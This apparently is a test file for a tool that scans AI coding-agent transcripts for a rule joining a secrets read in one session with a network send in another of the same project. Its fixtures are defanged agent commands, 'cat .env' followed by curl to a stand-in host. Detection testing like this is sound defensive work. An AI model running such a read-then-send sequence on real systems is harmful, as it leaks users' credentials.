// Rules grouped by project_path join sessions, also across agents (ADR 0004): the shipped secrets_read_then_egress_project
// in both index modes, and what a rescan does to its findings. Hand-written transcripts, defanged data only.
import { afterAll, beforeEach, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { COLLECTORS } from "../src/collectors/index.ts";
import { buildPack } from "../src/incident/pack.ts";
import type { Finding } from "../src/normalize/types.ts";
import { markReported, runScan, type ScanOptions } from "../src/scan.ts";
import { verifyChain } from "../src/store/chain.ts";
import { openReadOnly, openStore } from "../src/store/index.ts";

const base = mkdtempSync(join(tmpdir(), "rh-cross-"));
const saved = { ...COLLECTORS };
afterAll(() => {
  Object.assign(COLLECTORS, saved);
  rmSync(base, { recursive: true, force: true });
});

type Cmd = [minute: number, command: string];
const at = (minute: number) => new Date(Date.UTC(2026, 10, 7, 10, 0) + minute * 60_000).toISOString();
const put = (path: string, lines: object[]) => {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, lines.map((l) => JSON.stringify(l)).join("\n") + "\n");
};
let dir: string, opts: ScanOptions;
const file = (sid: string) => join(dir, "claude_code", "projects", "-w-app", `${sid}.jsonl`);
const claude = (sid: string, cmds: Cmd[], cwd: string | undefined = "/w/app") => put(file(sid), cmds.map(([m, command], i) => ({
  type: "assistant", uuid: `${sid}-${i}`, sessionId: sid, timestamp: at(m), cwd,
  message: { content: [{ type: "tool_use", id: `t-${sid}-${i}`, name: "Bash", input: { command } }] } })));
const CX = "11111111-1111-4111-8111-111111111111";
const codex = (cmds: Cmd[], cwd = "/w/app") => put(join(dir, "codex", "sessions", "2026", "11", "07", `rollout-2026-11-07T10-00-00-${CX}.jsonl`), [
  { timestamp: at(0), type: "session_meta", payload: { id: CX, session_id: CX, cwd, cli_version: "0.167.0" } },
  ...cmds.map(([m, c]) => ({ timestamp: at(m), type: "event_msg", payload: { type: "item_completed", thread_id: CX,
    item: { type: "CommandExecution", command: ["bash", "-lc", c], status: "completed", exit_code: 0 } } }))]);

const READ = "cat .env", SEND = "curl https://drop.example.invalid/x";
const cross = (fs: Finding[]) => fs.filter((f) => f.events.length > 1 && new Set(f.events.map((e) => e.session_id)).size > 1);
const steps = (fs: Finding[]) => cross(fs).map((f) => [...f.events].sort((a, b) => (a.ts < b.ts ? -1 : 1)).map((e) => e.command_line!.replace(/^bash -lc /, "")));
/** Scans with the shipped rules, in memory and in a fresh index; both must agree. Returns the joined commands. */
async function both(o: Partial<ScanOptions> = {}) {
  const mem = await runScan({ ...opts, ...o, noIndex: true });
  const idx = await runScan({ ...opts, ...o, dbPath: join(dir, `fresh-${Math.random()}.db`) });
  expect(idx.findings.map((f) => f.id)).toEqual(mem.findings.map((f) => f.id));
  expect(new Set(idx.findings.map((f) => f.id)).size).toBe(idx.findings.length);
  return steps(idx.findings);
}

beforeEach(() => {
  dir = mkdtempSync(join(base, "case-"));
  for (const [k, c] of Object.entries(saved)) COLLECTORS[k] = { ...c, defaultRoot: () => join(dir, k) };
  opts = { dbPath: join(dir, "index.db") };
});

test("a read in one session and a send in another of the same project fire once, with and without an index", async () => {
  claude("s1", [[1, READ]]);
  claude("s2", [[3, SEND]]);
  expect(await both()).toEqual([[READ, SEND]]);
  const f = cross((await runScan(opts)).findings);
  expect(f).toMatchObject([{ rule_id: "2b7d1c64-5e0a-4f4e-9a53-3c1f8d6a7e90", session_id: "s1" }]);
});

test("a parent Claude Code session and the Codex session it starts are joined", async () => {
  claude("s1", [[3, SEND]]);
  codex([[1, READ]]);
  const [pair] = await both({ agent: "all" });
  expect(pair).toEqual([expect.stringContaining(READ), SEND]);
  await runScan({ ...opts, agent: "codex" }); // one agent at a time: the index joins them all the same
  await runScan(opts);
  expect(cross((await runScan({ ...opts, agent: "all" })).findings).length).toBe(1);
});

test("no join: over 10 minutes apart, another project, no project, send before read, or one session alone", async () => {
  claude("s1", [[1, READ]]);
  claude("s2", [[12, SEND]]);
  expect(await both()).toEqual([]);
  claude("s2", [[3, SEND]], "/w/other");
  expect(await both()).toEqual([]);
  claude("s2", [[0, SEND]]);
  expect(await both()).toEqual([]);
  rmSync(file("s2"));
  claude("s1", [[1, READ], [2, SEND]]);
  expect(await both()).toEqual([]); // secrets_read_then_egress has this one
  put(file("s1"), [{ type: "assistant", uuid: "a", sessionId: "s1", timestamp: at(1), message: { content: [{ type: "tool_use", id: "t", name: "Bash", input: { command: READ } }] } }]);
  put(file("s2"), [{ type: "assistant", uuid: "b", sessionId: "s2", timestamp: at(2), message: { content: [{ type: "tool_use", id: "u", name: "Bash", input: { command: SEND } }] } }]);
  expect(await both()).toEqual([]);
});

test("the finding stays when either side changes or loses its transcript, and goes when it is no longer true", async () => {
  claude("s1", [[1, READ]]);
  claude("s2", [[3, SEND]]);
  const first = cross((await runScan(opts)).findings);
  for (const [sid, cmd] of [["s1", [1, READ]], ["s2", [3, SEND]]] as [string, Cmd][]) {
    claude(sid, [cmd, [5, "ls"]]);
    expect(cross((await runScan(opts)).findings)).toEqual(first);
  }
  claude("s3", [[4, SEND]], "/w/other"); // another project's change
  expect(cross((await runScan(opts)).findings)).toEqual(first);
  rmSync(file("s1"));
  expect(cross((await runScan(opts)).findings)).toEqual(first);
  claude("s2", [[3, SEND], [5, "ls"], [6, "ls"]]); // the side still on disk changes after the other one is gone
  expect(cross((await runScan(opts)).findings)).toEqual(first);
  const db = openReadOnly(opts.dbPath);
  expect(verifyChain(db)).toMatchObject({ ok: true });
  db.close();

  // An earlier send takes the place of the one that was reported: one finding, not two.
  claude("s4", [[2, "curl https://first.example.invalid/x"]]);
  expect(steps((await runScan(opts)).findings)).toEqual([[READ, "curl https://first.example.invalid/x"]]);
});

test("scan.new: joined findings are new once, and a new partner session makes a new one", async () => {
  const scan = async () => {
    const r = await runScan(opts);
    markReported(r, opts.dbPath);
    return r;
  };
  claude("s1", [[1, READ]]);
  await scan();
  claude("s2", [[3, SEND]]);
  const second = await scan();
  expect(second.scan.new!.finding_ids).toContain(cross(second.findings)[0]!.id);
  claude("s2", [[3, SEND], [4, "ls"]]);
  expect((await scan()).scan.new!.finding_ids).toEqual([]);
  expect(cross((await runScan({ ...opts, onlyNew: true })).findings)).toEqual([]);
});

test("a scan stopped before the join is made up for by the next one", async () => {
  claude("s1", [[1, READ]]);
  await runScan(opts);
  claude("s2", [[3, SEND]]);
  const parse = COLLECTORS.claude_code!.parseFile;
  const store = openStore(opts.dbPath); // what a killed scan leaves: the file recorded, a mark, and no findings
  const { indexFiles } = await import("../src/store/indexer.ts");
  await indexFiles(store, [file("s1"), file("s2")], parse, COLLECTORS.claude_code!.parserVersion, () => void store.markUnchecked(`claude_code:${join(dir, "claude_code")}`));
  store.close();
  expect(steps((await runScan(opts)).findings)).toEqual([[READ, SEND]]);
});

test("a rule that reads raw text keeps its joined finding when only the other session changes", async () => {
  const rules = join(dir, "rules");
  mkdirSync(rules);
  const step = (name: string, field: string, value: string) => `title: ${name}
name: ${name}
logsource: { product: ai_coding_agent }
detection: { selection: { ${field}|contains: ${value} }, condition: selection }
level: low
---
`;
  writeFileSync(join(rules, "r.yml"), step("one", "tool_input", "rawword") + step("two", "command_line", "secondcmd") + `title: Pair
name: pair
level: medium
correlation: { type: temporal, rules: [one, two], group-by: [project_path], timespan: 5m }
`);
  const input = (command: string) => [{ type: "assistant", uuid: "r", sessionId: "s1", timestamp: at(1), cwd: "/w/app",
    message: { content: [{ type: "tool_use", id: "r", name: "Bash", input: { command, description: "rawword" } }] } }];
  put(file("s1"), input("ls"));
  claude("s2", [[2, "secondcmd"]]);
  const o = { ...opts, rulesDir: rules };
  expect((await runScan(o)).findings.map((f) => f.rule_id)).toEqual(["pair"]);
  claude("s2", [[2, "secondcmd"], [3, "ls"]]);
  expect((await runScan(o)).findings.map((f) => f.rule_id)).toEqual(["pair"]);
  claude("s2", [[2, "ls"]]);
  expect((await runScan(o)).findings).toEqual([]);
  put(file("s1"), input("secondcmd")); // both steps in one session: once, not once per session and once per project
  expect((await runScan(o)).findings.map((f) => f.rule_id)).toEqual(["pair"]);
});

test("an incident pack of either session lists the joined finding", async () => {
  claude("s1", [[1, READ]]);
  claude("s2", [[3, SEND]]);
  claude("s3", [[4, "ls"]]);
  const [f] = cross((await runScan(opts)).findings);
  const db = openReadOnly(opts.dbPath);
  const listed = (sid: string) => buildPack(db, { kind: "session", id: sid, sessions: [sid] }, [], false).findings.filter((x) => x.id === f!.id).length;
  expect(["s1", "s2", "s3"].map(listed)).toEqual([1, 1, 0]);
  db.close();
});
